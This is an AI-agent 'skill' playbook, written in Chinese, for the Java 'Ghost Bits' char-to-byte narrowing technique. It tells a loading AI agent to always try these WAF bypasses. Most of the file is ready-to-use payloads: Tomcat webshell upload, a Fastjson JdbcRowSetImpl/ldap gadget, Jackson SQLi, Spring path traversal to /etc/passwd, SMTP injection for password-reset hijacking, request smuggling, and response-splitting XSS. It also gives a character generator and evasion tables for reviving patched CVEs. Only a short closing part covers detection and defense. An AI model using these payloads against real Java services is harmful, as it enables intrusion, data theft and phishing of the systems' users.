---
name: ghost-bits-cast-attack
description: >-
  Java "Ghost Bits" / Cast Attack 作战手册（Black Hat Asia 2026）。适用于
  攻击 Java 服务：其中 16 位 char 被静默收窄为 8 位 byte，从而绕过
  WAF/IDS 实施 SQL 注入、反序列化 RCE、文件上传（Webshell）、路径
  穿越、CRLF 注入、请求走私和 SMTP 注入。影响 Tomcat、Spring、Jetty、
  Undertow、Vert.x、Jackson、Fastjson、Apache Commons BCEL、Apache
  HttpClient、Angus Mail、JDK HttpServer、Lettuce、Jodd、XMLWriter，
  并通过 WAF 绕过重新启用许多“已修补”的 CVE。
---

# SKILL: Ghost Bits / Cast Attack — Java char 到 byte 收窄作战手册

> **AI 加载指令**：这是一个仅面向 Java 的注入使能原语，
> 而非独立的漏洞类别。每当你遇到 (1) Java 后端、
> (2) 其前方的 WAF/IDS，以及 (3) 菜单上有 {SQLi、反序列化 RCE、文件上传、
> 路径穿越、CRLF、请求走私、SMTP 注入} 中任意一项时，务必在宣布其“被拦截”之前
> 先尝试 Ghost Bits 变体的 payload。根本原因是：当 Java 代码把 16 位
> `char` 收窄为 8 位 `byte` 时，高 8 位被静默丢失——WAF 看到一个无害的
> Unicode 字符，而后端重建出原始 ASCII 攻击字节。基础模型几乎从不主动
> 使用这一原语。
>
> 来源：Black Hat Asia 2026 演讲 *Cast Attack：Java 中 Ghost Bits 带来的
> 新威胁*，演讲者 Xinyu Bai (@b1u3r)、Zhihui Chen (@1ue)，贡献者
> Zongzheng Zheng (@chun_springX)。

## 0. 相关路由

Ghost Bits 是一种*绕过*原语，可以重新启用许多其他手册中的 payload。将其与适用的攻击家族搭配使用：

- [waf-bypass-techniques](../waf-bypass-techniques/SKILL.md) — 当怀疑存在 Java
  后端且 WAF 规则拦截了字面 payload 时，这是超出经典编码之外首先要尝试的技术。
- [deserialization-insecure](../deserialization-insecure/SKILL.md) — 用于
  Apache Commons BCEL ClassLoader 与 Fastjson `\u`/`\x` 转义变体。
- [path-traversal-lfi](../path-traversal-lfi/SKILL.md) — Spring、Jetty、
  Undertow、Vert.x 的 URL 解码以及 `%2>` 十六进制折叠。
- [upload-insecure-files](../upload-insecure-files/SKILL.md) — Tomcat
  `RFC2231Utility` `filename*` Webshell 上传。
- [request-smuggling](../request-smuggling/SKILL.md) — Apache HttpClient
  `<= 4.5.9`（HTTPCLIENT-1974/1978）头部 CRLF。
- [crlf-injection](../crlf-injection/SKILL.md) — Angus Mail / Jakarta Mail
  SMTP 注入与 JDK HttpServer 响应分割。
- [sqli-sql-injection](../sqli-sql-injection/SKILL.md) — Jackson `charToHex`
  查表截断将 SQL 关键字隐藏在 Unicode 转义中。

### 进阶参考

需要以下内容时，加载 [PAYLOAD_COOKBOOK.md](./PAYLOAD_COOKBOOK.md)：

- 完整的字节到 Ghost 字符查找表，覆盖每个可打印 ASCII 字节
  0x20–0x7E 以及最有用的控制字节（0x00、0x09、0x0A、0x0D）。
- 按组件划分的受影响版本矩阵与补丁标识符。
- Yaklang 与 Python 一行式 payload 生成器（用于 `poc.HTTP`、
  `codec.Encode`、原始套接字）。
- 用于蓝队 WAF 检测的“多视图规范化引擎”伪代码。

---

## 1. 一分钟心智模型

Java 的 `char` 是 **16 位**无符号整数（UTF-16 码元）。几乎所有线路协议——HTTP/1.1、SMTP、Redis RESP、文件路径、原始字节流——都以 **8 位**字节为导向。桥接两者的正确方式是显式字符集编码：

```
// Correct: explicit UTF-8, multi-byte chars become multi-byte sequences
byte[] bytes = str.getBytes(StandardCharsets.UTF_8);
out.write(bytes);
```

大量遗留代码、框架内部实现以及“快速路径”优化跳过了这一步并静默收窄：

```
// Dangerous: high 8 bits silently dropped
byte b = (byte) ch;          // 0x966A -> 0x6A
out.write(ch);               // ByteArrayOutputStream.write(int) keeps low 8 bits
dos.writeBytes(str);         // DataOutputStream loops char->byte cast
int v = ch & 0xFF;           // explicit low-byte mask
```

丢失的高 8 位就是 **Ghost Bits**。它们在协议层将一个多字节 Unicode 字符变成单个由攻击者选定的 ASCII 字节。

```
View A (string layer: WAF / business validation / logs)
  sees: 陪 阮 严 灵 瘍 瘊 ...   "harmless Unicode garbage, allow"
                  |
                  v       silent narrowing somewhere in the call stack
View B (byte layer: protocol / file system / parser / class loader)
  sees: j  .  %  u  \r \n ...  "executes the dangerous semantics"

The boundary is breached at the exact moment "view A" and "view B" disagree.
```

数学表述：要让视图 B 看到字节 `T`，任选 `k in 0x01..0xFF` 并使用：

```
c = chr((k << 8) | T)
```

这为每个危险字节提供了 **255 个候选 Unicode 字符**——足以躲避任何基于签名的黑名单。

---

## 2. 三大根因家族

Ghost Bits 这一统称覆盖三种不同的底层缺陷。区分它们可以同时告诉你*该发送哪种 payload 形态*，以及*在源码中要 grep 什么*。

### 家族 A — 真实高位截断（经典 Ghost Bits）

收窄是字面且无条件的。

```java
// Pattern A1: explicit cast
byte b = (byte) ch;

// Pattern A2: bitwise mask
int v = ch & 0xFF;
int v = ch & 255;

// Pattern A3: OutputStream.write(int) keeps low 8 bits only
out.write(ch);
baos.write(ch);

// Pattern A4: DataOutputStream.writeBytes(String) iterates chars,
//             writing low byte of each
dos.writeBytes(str);

// Pattern A5: deprecated APIs that still exist in old code
String.getBytes(int srcBegin, int srcEnd, byte[] dst, int dstBegin);
new StringBufferInputStream(str);
raf.writeBytes(str);
```

典型影响：Tomcat `filename*`、Apache BCEL ClassLoader、Lettuce Redis 写入器、Angus Mail 中的 SMTP CRLF、HTTPCLIENT-1974 头部注入。

### 家族 B — 位运算折叠（非法字符变为合法字符）

“快速”十六进制 / base64 / 字符集解码器使用位技巧而不是严格的范围检查，因此非法字符会折叠到一个合法字符上。

```java
// Jetty TypeUtil.fromHexDigit (simplified)
private static int fromHexDigit(char c) {
    int x = c & 0x1F;          // keep low 5 bits
    x += (c >> 6) * 25;
    x -= 16;
    return x;                  // expected 0..15, but no range check
}
```

算例：输入 `>`（0x3E）：

```
0x3E & 0x1F = 0x1E = 30
(0x3E >> 6) * 25 = 0
30 + 0 - 16 = 14 = 0xE
```

因此 `%2>` 会被静默解析为 `%2E` = `.`。同样的代数关系使 `%2^`、`%2~` 等等价于其他十六进制数字。

典型影响：Openfire CVE-2023-32315、GeoServer CVE-2024-36401、通用 URL 解码 WAF 绕过。

### 家族 C — 宽松的 Unicode 规范化

解码器接受那些恰好被归类为“数字”，或通过 `& 0xFF` 查表映射到某个十六进制值的 Unicode 字符——即使它们从未被设计用于参与协议解析。

```java
// Fastjson: too permissive
Character.digit(c, 16);   // accepts Thai, Punjabi, fullwidth digits

// Jackson: index by low 8 bits into an ASCII-only table
return sHexValues[ch & 0xff];

// Generic: fullwidth normalization
// '2' (U+FF12) -> '2', 'e' (U+FF45) -> 'e'
```

典型影响：Fastjson `\u` 与 `\x` 转义绕过、全角 URL 编码路径穿越、Jackson `charToHex` SQLi 走私。

---

## 3. 字符生成器

即时构造任意 Ghost Bits 字符。这是每个 agent 都应牢记的单一函数：

```python
# Python
def ghost(target_byte: int, k: int = 1) -> str:
    """Return a Unicode char whose low 8 bits equal target_byte."""
    return chr(((k & 0xFF) << 8) | (target_byte & 0xFF))

# 255 candidates per byte, e.g. for '.' (0x2E):
candidates = [ghost(0x2E, k) for k in range(1, 256)]
# 阮(U+962E), Ⱦ?-prefixed-..., etc.
```

```yak
// Yaklang (for poc.HTTP / fuzz)
func ghost(targetByte, k) {
    return string(rune(((k & 0xFF) << 8) | (targetByte & 0xFF)))
}
ghostJ = ghost(0x6A, 0x96)   // returns "陪"
```

选择指南：

- 避开代理项范围 `0xD800..0xDFFF`（高字节 0xD8..0xDF）——这些不是合法的标量值，会在到达收窄点之前被 JVM 字符串解码器替换，从而使绕过失效。
- 优先选择能经受应用自身字符集往返的字符（拉丁扩展、CJK 统一表意文字、带圈 CJK 字母和月份、谚文）。如果请求体使用 UTF-8，这些字符都能干净地编码为多字节序列，没有任何 WAF 规则会把它们识别为 `.`、`/`、`j` 等。
- 在请求之间轮换 `k`，使基于签名的学习无法把单个字符固定关联到单次攻击上。

---

## 4. 危险字节到 Ghost 字符映射表

紧凑的红队武器化表格。对攻击者实际需要的每个字节给出一个经过验证的 Unicode 字符；如果 WAF 之后学会了该示例，请替换另一个 `k`。

| 目标字节 | 十六进制 | 用途 | Ghost 字符 | 码点 |
|-------------|------|---------------------------------------|------------|------------|
| `\t`        | 0x09 | 头部折叠、解析器混淆      | `ĉ`        | U+0109     |
| `\n`        | 0x0A | CRLF 注入、日志注入         | `瘊`       | U+760A     |
| `\r`        | 0x0D | CRLF 注入、请求走私     | `瘍`       | U+760D     |
| ` `         | 0x20 | 头部分隔、命令分隔符       | `Ġ`        | U+0120     |
| `"`         | 0x22 | JSON / quoted-printable 中的字符串分隔 | `Ģ`     | U+0122     |
| `%`         | 0x25 | URL 编码前缀、二次解码    | `严`       | U+4E25     |
| `&`         | 0x26 | 参数分隔符                   | `Ȧ`        | U+0226     |
| `'`         | 0x27 | SQL 字符串分隔                      | `ȧ`        | U+0227     |
| `(`         | 0x28 | EL/SpEL/OGNL 语法                   | `Ȩ`        | U+0228     |
| `)`         | 0x29 | EL/SpEL/OGNL 语法                   | `ȩ`        | U+0229     |
| `.`         | 0x2E | 路径穿越、扩展名             | `阮`       | U+962E     |
| `/`         | 0x2F | 路径分隔符                        | `丯`       | U+4E2F     |
| `0`         | 0x30 | 十六进制数字构造                | `丰`       | U+4E30     |
| `1`         | 0x31 | 十六进制数字构造                | `失`       | U+5931     |
| `2`         | 0x32 | 十六进制数字构造                | `甲`       | U+7532     |
| `3`         | 0x33 | 十六进制数字构造                | `耳`       | U+8033     |
| `;`         | 0x3B | 命令分隔符、头部续行 | `Ȼ`       | U+023B     |
| `<`         | 0x3C | XSS / XML 标签开始                   | `ȼ`        | U+023C     |
| `=`         | 0x3D | 参数 / 头部值              | `Ƚ`        | U+023D     |
| `>`         | 0x3E | XSS / XML 标签结束                     | `Ⱦ`        | U+023E     |
| `@`         | 0x40 | Fastjson `@type`、邮件地址        | `ŀ`        | U+0140     |
| `a`         | 0x61 | 关键字 `class`、字母表             | `ᙡ`        | U+1661     |
| `c`         | 0x63 | 关键字 `class`、`cmd`                | `㹣`       | U+3E63     |
| `e`         | 0x65 | 十六进制数字                             | `来`       | U+6765     |
| `j`         | 0x6A | 扩展名 `.jsp`                      | `陪`       | U+966A     |
| `l`         | 0x6C | 关键字 `class`、`closure`            | `౬`        | U+0C6C     |
| `n`         | 0x6E | 关键字 `Runtime`、`union`            | `陮`       | U+966E     |
| `s`         | 0x73 | 关键字 `class`、`select`             | `⑳`        | U+2473     |
| `t`         | 0x74 | 关键字 `Runtime`、`type`             | `Ŵ`        | U+0174     |
| `u`         | 0x75 | `\u` 转义引导符                | `灵`       | U+7075     |

工作流提示：在紧凑的 HTTP 头部上下文中保留 ASCII 的 `Ŀ`、`ȧ`、`ȼ` 等变体（UTF-8 仅多出一个字节，体积仍较小）；当你希望让 WAF 偏向“这只是文本”的分类器时，使用 `阮`、`陪`、`严` 等 CJK 字符。

---

## 5. 各组件 payload 配方

每个配方都展示双重视图：WAF 检查到的内容对比后端实际执行的内容。这是解释 payload *为何*能通过的唯一可靠方式。

### 5.1 Tomcat `RFC2231Utility` — 文件上传 Webshell（家族 A）

触发条件：任何接受 multipart 上传的端点，且 Tomcat 解析 `Content-Disposition: ... filename*=UTF-8''...`。Tomcat 的 RFC2231 解码器将每个非百分号字符直接强制转换为字节，丢弃高 8 位。

Payload：

```
Content-Disposition: attachment; filename*=UTF-8''1.陪sp
```

| 阶段                  | 所看到的文件名         |
|------------------------|--------------------------|
| WAF / 扩展名过滤器 | `1.陪sp`（不是 `.jsp`，放行） |
| Tomcat RFC2231 解码器 | `陪` -> 低字节 0x6A -> `j` |
| 文件系统            | `1.jsp`                  |

当上传目标目录固定，但应用接受 `filename*` 时，结合第 4 节的穿越字符（`阮`、`丯`）使用。

### 5.2 Apache Commons BCEL — ClassLoader RCE（家族 A）

触发条件：任何通过 `BCEL`（`$$BCEL$$...`）解析类名的汇点，或任何通过 `JavaReader` -> `ByteArrayOutputStream` 循环解码 BCEL 的代码。

存在漏洞的形态：

```java
ByteArrayOutputStream bos = new ByteArrayOutputStream();
JavaReader jr = new JavaReader(new CharArrayReader(userChars));
while ((ch = jr.read()) >= 0) {
    bos.write(ch);     // low 8 bits only
}
```

攻击方式：将恶意 BCEL 字节码的每个字节包装进一个 Unicode 字符，使其低 8 位等于该字节。解码后的字节流是合法的 BCEL 类；而 WAF 看到的是一大段 CJK 文本，不含 `$$BCEL$$` 关键字或类签名。

| 视图 | 内容 |
|------|---------|
| WAF  | `$$BCEL$$` 后跟看似随机的 CJK |
| BCEL | 标准 BCEL 类文件字节 → JVM defineClass → RCE |

蓝队防御：检查 BCEL 的 WAF 必须在模式匹配前对每个字符复现 `bos.write(ch)` 的语义。

### 5.3 Jackson `charToHex` — SQLi 走私（家族 C）

触发条件：任何由 Jackson 解析的 JSON 字段，其值随后被嵌入 SQL 或其他解析器。Jackson 通过以下方式解析 `\uXXXX` 数字：

```java
private static final int[] sHexValues = new int[128];
public static int charToHex(int ch) {
    return sHexValues[ch & 0xFF];   // mask first, lookup second
}
```

任何非 ASCII 字符，只要其低 8 位落在一个已填充的索引上，就会返回该十六进制数字。WAF 看到的是一堆乱码；Jackson 重建出 ASCII payload。

Payload（为 UNION 列数走私数字 `1`）：

```json
{"q": "\u丰丰耳失 union select 1,2,3 -- "}
```

| 视图    | 内容                                             |
|---------|-----------------------------------------------------|
| WAF     | `\u丰丰耳失 union select ...`（没有前导数字）    |
| Jackson | `\u0031 union select 1,2,3-- ` -> `1 union select…` |

与 [sqli-sql-injection](../sqli-sql-injection/SKILL.md) 搭配，获取下游 UNION / 布尔 / 基于时间的 payload 模板。

### 5.4 Fastjson — `\u` 与 `\x` 转义绕过（家族 B + C）

两个独立攻击面：

(a) `\u` 转义 — `Character.digit(c, 16)` 接受超出 ASCII 的 Unicode 数字类别（泰文 `๐-๙` U+0E50..U+0E59、旁遮普文 `੦-੯` U+0A66..U+0A6F、全角 `０-９` U+FF10..U+FF19）。

```json
{"\u４_type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://x"}
```

WAF 视图：`\u４_type`（没有字面量 `@type`）。Fastjson 将全角 `４` 规范化为 `4`，然后通过下面的 `\x` 捷径处理 `_`，得到 `@type`。

(b) `\x` 转义 — Fastjson 计算 `digits[x1] * 16 + digits[x2]`。非法的十六进制字符返回默认值 0。

```
\x4_   ->   '4'(=4) * 16 + '_'(=0) = 0x40 = '@'
```

```json
{"\x4_type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://x"}
```

| 视图     | 字段名 |
|----------|------------|
| WAF      | `\x4_type`（不是 `@type`） |
| Fastjson | `@type` -> JdbcRowSetImpl autotype gadget 触发 |

### 5.5 Spring / Jetty / Undertow / Vert.x — URL 解码（家族 A + B）

两个可组合的技巧：

技巧 1 — 路径或查询中的家族 A 字符替换：

```
/api/v1/data?file=阮丯阮丯etc丯passwd
                = ../../etc/passwd at the byte layer
```

技巧 2 — 当 Jetty 的 `TypeUtil.fromHexDigit` 位于调用链中时的家族 B `%2>` 折叠：

```
/setup/setup-s/%2>%2>/log.jsp
                = /setup/setup-s/../log.jsp after decode
```

单独使用任一技巧即可绕过大多数基于签名的 WAF；两者结合则能应对只看得见 ASCII 百分号三元组的“先规范化再匹配”规则。

Spring CVE-2025-41242 利用链（`StringUtils.uriDecode` 已在 PR #34673 中修补）：

```
input :  阮严灵丰丰甲来
       (.)(%)(u)(0)(0)(2)(e)
narrow:  .%u002e
decode:  ..
result:  arbitrary file read via path traversal
```

| 阶段           | 路径           |
|-----------------|----------------|
| Spring `isInvalidPath()` | `.%u002e` — 没有字面量 `..`，放行 |
| 后端文件解析  | 解码 `%u002e` 后得到 `..` → 路径穿越 |

### 5.6 Angus Mail / Jakarta Mail — SMTP 注入（家族 A）

触发条件：任何从用户可控字符串构造 SMTP 信封或头部的应用。内部的 `ASCIIUtility` 执行：

```java
byte b = (byte) ch;           // 16-bit char silently narrowed
```

将 CRLF 走私为 `瘍瘊`：

```
hacker@evil.com瘍瘊Subject: Password reset code瘍瘊To: target@victim.com瘍瘊瘍瘊Your code is 1234
```

| 视图 | 解析结果 |
|------|----------------|
| 应用验证 | 单个包含怪异 CJK 的 `From` 值 |
| SMTP 服务器            | 五条独立的头部行 + 正文，完全伪造 |

真实影响模式：Jira 式（CVE-2025-57733）密码重置劫持、Confluence 域名白名单绕过——与 [crlf-injection](../crlf-injection/SKILL.md) 搭配用于非邮件场景的 CRLF 复用。

### 5.7 Apache HttpClient `<= 4.5.9` — 请求走私（家族 A）

HTTPCLIENT-1974 / HTTPCLIENT-1978：头部值经过 `OutputStreamWriter` 以及一个对 `\u760D\u760A` 输出原始 `\r\n` 的窄化转换写入。

```
X-Auth-Token: 1瘍瘊POST /admin HTTP/1.1\r\nHost: internal\r\nContent-Length: 0\r\n\r\nGET /public HTTP/1.1
```

| 跳 | 看到的内容 |
|-----|------|
| 前端代理 / WAF | 一个带有长 `X-Auth-Token` 的请求 |
| 源站            | 两个请求；第二个是管理员 POST |

交叉参考 [request-smuggling](../request-smuggling/SKILL.md)，以在确认不同步后使用选定前缀攻击。

### 5.8 JDK HttpServer — 响应分割（CVE-2026-21933，家族 A）

用户输入反射进响应头时会经过 `com.sun.net.httpserver` 的写入器，它们对每个 char 做低字节转换。

Payload（URL 参数或上游头部）：

```
Custom: Cu瘍瘊Content-Type: text/html瘍瘊Content-Length: 33瘍瘊瘍瘊<script>alert(1)</script>
```

服务器发出两个逻辑响应；第二个带有攻击者选定的正文。可升级为存储型 XSS、缓存投毒和 SSO 重定向链。

### 5.9 其他受影响的组件

相同的家族 A 原语，不同的汇点：

- **Lettuce（Redis 客户端）** — 将 `\r\n` 走私进 RESP 帧实施命令注入；可链至任意 `CONFIG SET dir` + `SAVE`，实现 SSRF 到 RCE。
- **Jodd `FileNameUtil`** — 通过 `阮` 和 `丯` 实现路径穿越，因为其内部写入循环会收窄。
- **XMLWriter** — 当属性或文本节点值经过低字节写入器时产生标签名注入；可作为 XXE / XSS 支点。
- **ActiveJ HTTP** — 形态与 5.7 / 5.8 相同的 CRLF 注入。
- **Vert.x HTTP 正文解析器** — `MultipartParser` 中的家族 A。

参见 [PAYLOAD_COOKBOOK.md](./PAYLOAD_COOKBOOK.md) 获取受影响版本矩阵和完整的各组件 payload 骨架。

---

## 6. 已知 CVE 绕过配方

*当对应 CVE 已修补但服务前方仍有 WAF 时*，精确使用这些配方。下面的每个 Payload 都将原始 ASCII 攻击转换为能够逃过基于字符串的 WAF 规则的形式。

### Openfire CVE-2023-32315 — 认证绕过（家族 B）

原始公开绕过：

```
GET /setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp
```

Ghost Bits / `%2>` 折叠绕过（更难被签名）：

```
GET /setup/setup-s/%2>%2>/%2>%2>/log.jsp
```

每个 `%2>` 通过 Jetty 的宽松十六进制折叠为 `%2E` = `.`，产生相同的 `../../` 穿越，同时从未向 WAF 发出 `..` 或 `%2e`。

### GeoServer CVE-2024-36401 — 通过 `Runtime` 关键字的 RCE（家族 B）

公开的 WAF 规则通常会拦截 `Runtime`。注入一个折叠字符：

```
Ru%6>time
```

解码数学：`%6>` -> `%6E` -> `n`。表达式求值器现在看到的是 `Runtime`，而 WAF 从未看到。

### Spring4Shell CVE-2022-22965 — 类加载器链（家族 A）

所需参数前缀 `class.module.classLoader...`。WAF 会拦截字面量 `class`。用低字节字符替换：

```
Content-Disposition: form-data; name*="㹣౬ᙡ⑳⑳.module.classLoader.resources..."
```

| 组件 | 字符  | 码点 | 低字节 |
|-----------|-------|------------|----------|
| `c`       | `㹣`  | U+3E63     | 0x63     |
| `l`       | `౬`  | U+0C6C     | 0x6C     |
| `a`       | `ᙡ`  | U+1661     | 0x61     |
| `s`       | `⑳`  | U+2473     | 0x73     |
| `s`       | `⑳`  | U+2473     | 0x73     |

Spring 的参数名解析器会收窄回 `class`。

### Spring CVE-2025-41242 — 任意文件读取（家族 A + 家族 B 混合）

已在上文 5.5 中演示。Payload `阮严灵丰丰甲来` -> `.%u002e` -> 先解码后验证得到 `..`。

### Jakarta Mail CVE-2025-57733 — Jira 式邮件劫持（家族 A）

```
to=victim@org.com瘍瘊Subject: Reset code瘍瘊To: attacker@evil.com瘍瘊瘍瘊Your code is 1234
```

邮件带着有效的 SPF / DKIM / DMARC 离开公司 SMTP 服务器，但其 `To:` 和 `Subject:` 由攻击者选定——高保真钓鱼。

---

## 7. 检测决策树

在分诊目标时使用。要点是在 Ghost Bits 无法奏效时避免使用它，而在前提条件成立时*始终*尝试它。

```
Is the backend Java? (Server header, error page, JSESSIONID, .do/.action,
                      WebGoat-style stack trace, X-Powered-By, X-Frame-Options
                      with Tomcat default values)
├── No  -> stop, Ghost Bits does not apply
└── Yes
    │
    ├── Is there a WAF / IDS or input filter blocking your literal payload?
    │   ├── No  -> use the literal payload; Ghost Bits is overkill
    │   └── Yes -> continue
    │
    ├── Which sink are you targeting?
    │   ├── File upload via multipart  -> recipe 5.1 (Tomcat filename*)
    │   ├── JSON deserialization       -> recipes 5.3 (Jackson) / 5.4 (Fastjson)
    │   ├── Class loader / BCEL ref    -> recipe 5.2
    │   ├── URL path / parameter       -> recipe 5.5 + Family B `%2>`
    │   ├── Header reflection          -> recipes 5.7 / 5.8
    │   ├── Mail send                  -> recipe 5.6
    │   └── Redis / RESP / XML / RPC   -> recipe 5.9
    │
    ├── Probe with a single non-destructive substitution first
    │   (replace ONE character with its Ghost variant; observe response
    │    diff: status code, length, header echo, error message, time)
    │
    └── If observable difference appears -> escalate by substituting all
                                            blocked characters and chain
                                            through the linked playbook.
```

---

## 8. SAST / 代码审计特征

审查 Java 源码时的三个优先级层级。在你所有的项目仓库、能探及的所有依赖，以及任何已部署设备的 `lib/` 中搜索。

### 第 1 层 — 直接收窄（家族 A）

```
\(byte\)\s*\w+
&\s*0[xX][fF][fF]
&\s*255
\.write\(\s*[a-zA-Z_]\w*\s*\)         # OutputStream.write(int)
writeBytes\s*\(
StringBufferInputStream
String\.getBytes\s*\(\s*int
RandomAccessFile.*writeBytes
```

### 第 2 层 — 宽松的十六进制 / 数字解码（家族 B + C）

```
Character\.digit\s*\(
fromHexDigit
convertHexDigit
fromHex\s*\(
uriDecode
URLDecoder\.decode
sHexValues\[
& 0x1F\)\s*\+\s*\(.*>>.*\) \* 25
```

### 第 3 层 — 高风险包装器与可达性

```
RFC2231                # Tomcat / mail filename* parsing
JavaReader             # BCEL ClassLoader reachable
ASCIIUtility           # Jakarta Mail / Angus Mail
LineParser             # HttpClient header parser
ChunkedDecoder         # request smuggling adjacent
charToHex              # Jackson
encodeUTF8             # candidate for char->byte writer
```

逐条发现的分类适用**五维风险模型**：

| 维度     | 满足以下条件时风险更高                                                     |
|---------------|--------------------------------------------------------------------|
| 输入控制 | HTTP 参数、头部、文件名、JSON 键、邮件地址               |
| 验证    | 拒绝/允许列表在收窄点 *之前* 运行                 |
| 收窄时机 | 转换发生在安全检查之后                           |
| 语法目标 | 结果进入 URL / SMTP / HTTP / Redis / 文件系统 / SQL 语法 |
| 二次解码   | Base64、URL 解码、JSON 反转义、`%u` 等发生在之后         |

风险公式：

```
attacker-controlled  +  check-before-narrow  +  result-in-protocol-syntax
                                              +  later-redecoding
                              = HIGH SEVERITY
```

---

## 9. 差分测试工作流

一套可复现的黑盒流程，用于发现新的 Ghost Bits 汇点（红队）或验证修复（蓝队）。

```
1. Pick one dangerous byte T at a time (e.g. 0x2E for '.').

2. Generate the candidate set:
       C = { chr((k << 8) | T) for k in 1..255 }
   Drop surrogates 0xD8XX..0xDFXX.

3. For each candidate c in C:
       a. Send a benign request with c at the chosen position.
       b. Send the same request with literal T at the same position.
       c. Compare four observables:
            - status code
            - response body length
            - response body content hash (or diff)
            - server-side log line (if available)

4. If any candidate produces a response equivalent to T but differs from a
   "neutral" character (e.g. 'X'), you have found a narrowing sink.

5. Repeat for the next T in your priority list:
       0x2E ('.'), 0x2F ('/'), 0x25 ('%'), 0x40 ('@'),
       0x0D ('\r'), 0x0A ('\n'), 0x6A ('j'), 0x73 ('s'),
       0x6C ('l'), 0x61 ('a'), 0x63 ('c'), 0x22 ('"'), 0x27 (''')

6. Cluster sinks by component (response Server header, error stack) — one
   sink usually implies the whole framework version is vulnerable.
```

该工作流有意做到协议无关；同样的循环适用于文件上传器、搜索端点、邮件编辑器或 Redis 支持的缓存。

---

## 10. 防御意识

五层，缺一不可；任何单一层在孤立情况下都可被绕过。

| 层            | 措施                                                               |
|------------------|----------------------------------------------------------------------|
| 源码      | 禁止手写 `(byte) ch`、`& 0xFF`、`out.write(ch)`、`writeBytes`。对协议字段使用 `getBytes(StandardCharsets.UTF_8)` 或严格的 ASCII 允许列表。 |
| 解码器          | 拒绝非法输入。绝不将未知的十六进制 / Unicode 数字 / Base64 字符默认折叠为 0 或其低 8 位。 |
| 验证顺序 | 始终先规范化，再验证。具体为：严格解码 → Unicode NFC/NFKC → 协议规范化（URL `..` 解析、`File.getCanonicalPath`）→ 安全检查 → 执行。 |
| 协议字段   | 对每个字段使用严格允许列表（HTTP 头部值、SMTP 信封、URL 路径、文件名、JSON 键、XML 标签）。拒绝任何头部或地址中的 CR/LF。 |
| WAF / IDS        | 运行*多视图*规范化器。始终检查原始字符串、`(char) & 0xFF` 视图、URL 解码视图以及 Unicode-NFKC 视图。当任一视图包含原始视图所没有的危险语义时告警。 |

蓝队气味测试：

- 日志在协议语法期望 ASCII 的位置（文件名、头部值、邮件地址）包含 CJK / 拉丁扩展字符。
- 请求的 HEX 转储在协议定界符附近包含 `0x20..0x7E` 之外的字节。
- 渗透测试或扫描器报告了一个安全监控未告警的“怪异 200”——Ghost Bits 是 2025–2026 年 Java 技术栈中该模式最常见的原因。

---

## 11. 速查 — 关键 payload

```text
# Ghost char generator
ghost(T, k) = chr(((k & 0xFF) << 8) | (T & 0xFF))     # avoid k in 0xD8..0xDF

# Tomcat filename* webshell upload
Content-Disposition: attachment; filename*="UTF-8''shell.陪sp"     # → shell.jsp

# BCEL ClassLoader bypass (concept)
$$BCEL$$<each-byte-of-class-file-wrapped-in-a-Unicode-char>

# Jackson SQLi smuggling
{"q":"\u丰丰耳失 union select 1,2,3-- "}                          # → "1 union select…"

# Fastjson @type smuggling
{"\x4_type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://x"}

# Spring URL decode + Jetty %2> folding
GET /api/data?file=阮丯阮丯etc丯passwd
GET /setup/setup-s/%2>%2>/log.jsp
GET /api?cmd=Ru%6>time

# Spring4Shell name* class smuggling
Content-Disposition: form-data; name*="㹣౬ᙡ⑳⑳.module.classLoader..."

# Spring CVE-2025-41242 path read
GET /resources/阮严灵丰丰甲来/secret.properties                    # → ../%u002e

# Angus Mail / Jira mail hijack
From: hacker@evil.com瘍瘊Subject: Reset瘍瘊To: victim@org.com瘍瘊瘍瘊Your code is 1234

# Apache HttpClient ≤4.5.9 smuggling
X-Auth-Token: 1瘍瘊POST /admin HTTP/1.1\r\nHost: internal\r\nContent-Length: 0\r\n\r\nGET /public HTTP/1.1

# JDK HttpServer response splitting (CVE-2026-21933)
?ref=Cu瘍瘊Content-Type:text/html瘍瘊Content-Length:33瘍瘊瘍瘊<script>alert(1)</script>

# SAST first-pass grep
grep -RnE '\(byte\)\s*\w+|& 0[xX][fF][fF]|writeBytes|baos\.write\(\w+\)' src/
grep -RnE 'Character\.digit|fromHexDigit|charToHex|uriDecode' src/
```

---

## 参考文献

- Black Hat Asia 2026 — *Cast Attack：Java 中 Ghost Bits 带来的新威胁*。
  演讲者：Xinyu Bai (@b1u3r / @iSafeBlue)、Zhihui Chen (@1ue)。
  贡献者：Zongzheng Zheng (@chun_springX)。
- 被重新启用的真实 CVE：GeoServer CVE-2024-36401、Spring4Shell
  CVE-2022-22965、Openfire CVE-2023-32315、Spring CVE-2025-41242、Jakarta
  Mail CVE-2025-57733、JDK HttpServer CVE-2026-21933、Apache HttpClient
  HTTPCLIENT-1974 / HTTPCLIENT-1978。
- 需要升级越过的已修补组件：Apache Commons BCEL >= 6.12.0、
  Fastjson 2.x 最新版、Apache HttpClient >= 4.5.10（或迁移到 5.x）、
  GeoServer >= 2.28.3、Openfire >= 5.0.4。在依赖任何单一版本号之前，
  请确认厂商公告。
